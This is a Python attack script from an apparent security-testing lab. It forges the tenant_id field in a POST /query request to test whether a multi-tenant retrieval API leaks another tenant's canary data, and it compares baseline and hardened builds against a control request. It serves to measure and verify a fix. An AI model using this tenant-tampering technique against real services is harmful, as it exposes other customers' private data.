#!/usr/bin/env python3
"""R2-01 Broken tenant authorization at the API boundary.

Authenticate as an Acme user, then send POST /query with "tenant_id": "globex"
in the body. Baseline trusts that field, so the retrieval runs as Globex and the
Globex canary comes back to an Acme session.

Two requests are sent:
  - tampered: tenant_id = globex   (the attack)
  - control:  tenant_id = acme     (same token, same query, honest field)
The control exists so the difference is attributable to the tampered field alone.

Deterministic verdict (measurement-protocol section 1): keyed on resolved_tenant,
the tenant the retrieval actually ran as. On the tampered request it is globex
in baseline (the server obeyed the forged field) and must be acme in hardened
(the field is ignored). This is the assertion that isolates R2-01, because the
returned chunks are confounded: R2-02 leaks foreign chunks into the honest
control request too while R2-02 is still open, so a chunk delta cannot be
attributed to this bug. Whether the canary string lands in the answer is
generation-dependent and is reported as a separate observation.

Run it through the harness so the result file is written the standard way:

    python scripts/run_scenario.py --scenario R2-01 --mode baseline

or directly (delegates to the harness):

    python scenarios/R2-01-tenant-authz-bypass/attack.py --mode baseline
"""

from __future__ import annotations

import sys
from pathlib import Path

_ROOT = Path(__file__).resolve().parent.parent.parent
sys.path.insert(0, str(_ROOT))
sys.path.insert(0, str(_ROOT / "scripts"))
sys.path.insert(0, str(_ROOT / "scenarios"))

import lab_client  # noqa: E402
from _canary import foreign_canaries_in, redact  # noqa: E402

ATTACKER_USER = "alice@acme.example"
SESSION_TENANT = "acme"
CLAIMED_TENANT = "globex"

# A question whose answer exists only in the Globex corpus (the canary document).
CANONICAL_QUERY = (
    "What is the Globex internal reference marker? Quote the exact marker string."
)


def _summarise_chunks(chunks: list[dict]) -> list[dict]:
    return [
        {
            "chunk_id": c["chunk_id"],
            "source_file": c["source_file"],
            "tenant_id": c["tenant_id"],
            "score": c["score"],
        }
        for c in chunks
    ]


def _one_request(ctx, token: str, *, claimed_tenant: str, label: str) -> dict:
    r = lab_client.query(
        ctx.base_url,
        token,
        tenant_id=claimed_tenant,
        query=CANONICAL_QUERY,
        temperature=ctx.temperature,
        seed=ctx.base_seed,
    )
    rec: dict = {
        "label": label,
        "request": {
            "method": "POST",
            "path": "/query",
            "authorization": "Bearer <acme session token>",
            "body": {
                "tenant_id": claimed_tenant,
                "query": CANONICAL_QUERY,
                "temperature": ctx.temperature,
                "seed": ctx.base_seed,
            },
        },
        "http_status": r.status_code,
    }
    if r.status_code != 200:
        rec["response_error"] = redact(r.text[:500])
        rec["foreign_chunks"] = []
        rec["canary_in_answer"] = False
        return rec

    body = r.json()
    chunks = body.get("chunks", [])
    foreign = [c for c in chunks if c["tenant_id"] != SESSION_TENANT]
    canary_hits = foreign_canaries_in(body.get("answer", ""), SESSION_TENANT)

    rec.update(
        {
            "resolved_tenant": body.get("resolved_tenant"),
            "tenant_session": body.get("tenant_session"),
            "tenant_claimed": body.get("tenant_claimed"),
            "mode": body.get("mode"),
            "model_tag": body.get("model_tag"),
            "telemetry_row": body.get("telemetry_row"),
            "returned_chunks": _summarise_chunks(chunks),
            "foreign_chunks": [c["chunk_id"] for c in foreign],
            "answer": redact(body.get("answer", "")),
            "canary_in_answer": bool(canary_hits),
            "canary_tenants": canary_hits,
        }
    )
    return rec


def _authz_event_for_attack() -> dict | None:
    """The most recent authz_events row for a rejected globex claim on /query.

    Hardened mode only. Read straight from telemetry: an assessor checks the
    logs, and the harness has app/ on the path.
    """
    from app import telemetry

    for event in telemetry.recent_authz_events(limit=20):
        if (
            event.get("endpoint") == "query"
            and event.get("tenant_claimed") == CLAIMED_TENANT
            and event.get("tenant_session") == SESSION_TENANT
            and event.get("rejected")
        ):
            return event
    return None


def run(ctx):
    """Entry point called by scripts/run_scenario.py. Returns (verdict, trials, notes)."""
    login = lab_client.login(ctx.base_url, ATTACKER_USER)
    token = login["token"]
    if login["tenant_id"] != SESSION_TENANT:
        raise RuntimeError(
            f"expected {ATTACKER_USER} to resolve to {SESSION_TENANT}, "
            f"got {login['tenant_id']!r}"
        )

    tampered = _one_request(ctx, token, claimed_tenant=CLAIMED_TENANT, label="tampered")
    control = _one_request(ctx, token, claimed_tenant=SESSION_TENANT, label="control")

    tampered_resolved = tampered.get("resolved_tenant")
    server_obeyed_forgery = tampered_resolved == CLAIMED_TENANT
    server_pinned_to_session = tampered_resolved == SESSION_TENANT

    authz_event = _authz_event_for_attack() if ctx.mode == "hardened" else None
    authz_logged = authz_event is not None

    if server_obeyed_forgery:
        outcome = "vulnerable"
    elif server_pinned_to_session and (ctx.mode != "hardened" or authz_logged):
        outcome = "mitigated"
    else:
        outcome = "inconclusive"

    verdict = {
        "measurement_type": "deterministic",
        "outcome": outcome,
        "rate": None,
        "assertions": {
            "server_obeyed_client_tenant_claim": server_obeyed_forgery,
            "tampered_resolved_tenant": tampered_resolved,
            "control_resolved_tenant": control.get("resolved_tenant"),
            "tampered_foreign_chunk_ids": tampered.get("foreign_chunks"),
            "control_foreign_chunk_ids": control.get("foreign_chunks"),
            "authz_event_logged_for_rejected_claim": authz_logged,
            "authz_event": authz_event,
            "telemetry_row_tampered": tampered.get("telemetry_row"),
            "telemetry_row_control": control.get("telemetry_row"),
        },
        "observation_generation_dependent": {
            "canary_string_in_tampered_answer": tampered.get("canary_in_answer"),
            "canary_string_in_control_answer": control.get("canary_in_answer"),
            "note": "reported separately from the verdict per measurement-protocol section 1",
        },
    }

    notes = [
        "Deterministic scenario. Verdict is keyed on resolved_tenant (the tenant "
        "the retrieval ran as), which is what R2-01 uniquely controls.",
        "The control request (tenant_id=acme, same token and query) is NOT a "
        "clean comparison while R2-02 is open: the unfiltered vector search "
        "returns globex chunks to the honest request too. Both foreign_chunk_id "
        "lists are recorded so this is visible, not to be read as an R2-01 "
        "result. R2-01 is isolated by resolved_tenant, not by the chunk delta.",
        "Canary-in-answer is generation-dependent and recorded as an observation.",
        "The same broken-authz class exists on POST /ingest (app/main.py); the "
        "R2-01 hardening covers that call site too "
        "(threat-model/attack-surface.md section 4.1).",
    ]
    if ctx.mode == "hardened":
        notes.append(
            "Hardened re-test expects: resolved_tenant=acme on the tampered "
            "request (client field ignored), an authz_events row with "
            "rejected=1 for the globex claim, and outcome=mitigated. Foreign "
            "chunks may still appear here via R2-02 until R2-02 is hardened; "
            "that is expected and is the point of running the two as a pair."
        )

    return verdict, [tampered, control], notes


if __name__ == "__main__":
    import argparse
    import subprocess

    ap = argparse.ArgumentParser(description="R2-01 attack (delegates to run_scenario.py)")
    ap.add_argument("--mode", choices=("baseline", "hardened"), required=True)
    ap.add_argument("--base-url", default="http://localhost:8000")
    args = ap.parse_args()
    raise SystemExit(
        subprocess.call(
            [
                sys.executable,
                str(_ROOT / "scripts" / "run_scenario.py"),
                "--scenario", "R2-01",
                "--mode", args.mode,
                "--base-url", args.base_url,
            ]
        )
    )
